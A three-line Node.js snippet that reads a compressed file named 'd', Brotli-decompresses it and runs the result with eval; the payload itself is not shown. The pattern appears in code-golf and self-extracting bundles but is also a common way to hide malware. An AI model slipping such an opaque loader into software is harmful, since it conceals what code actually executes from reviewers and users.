let r=require,
d=r('fs').readFileSync(__dirname+'/d')
eval(r('zlib').brotliDecompressSync(d)+'')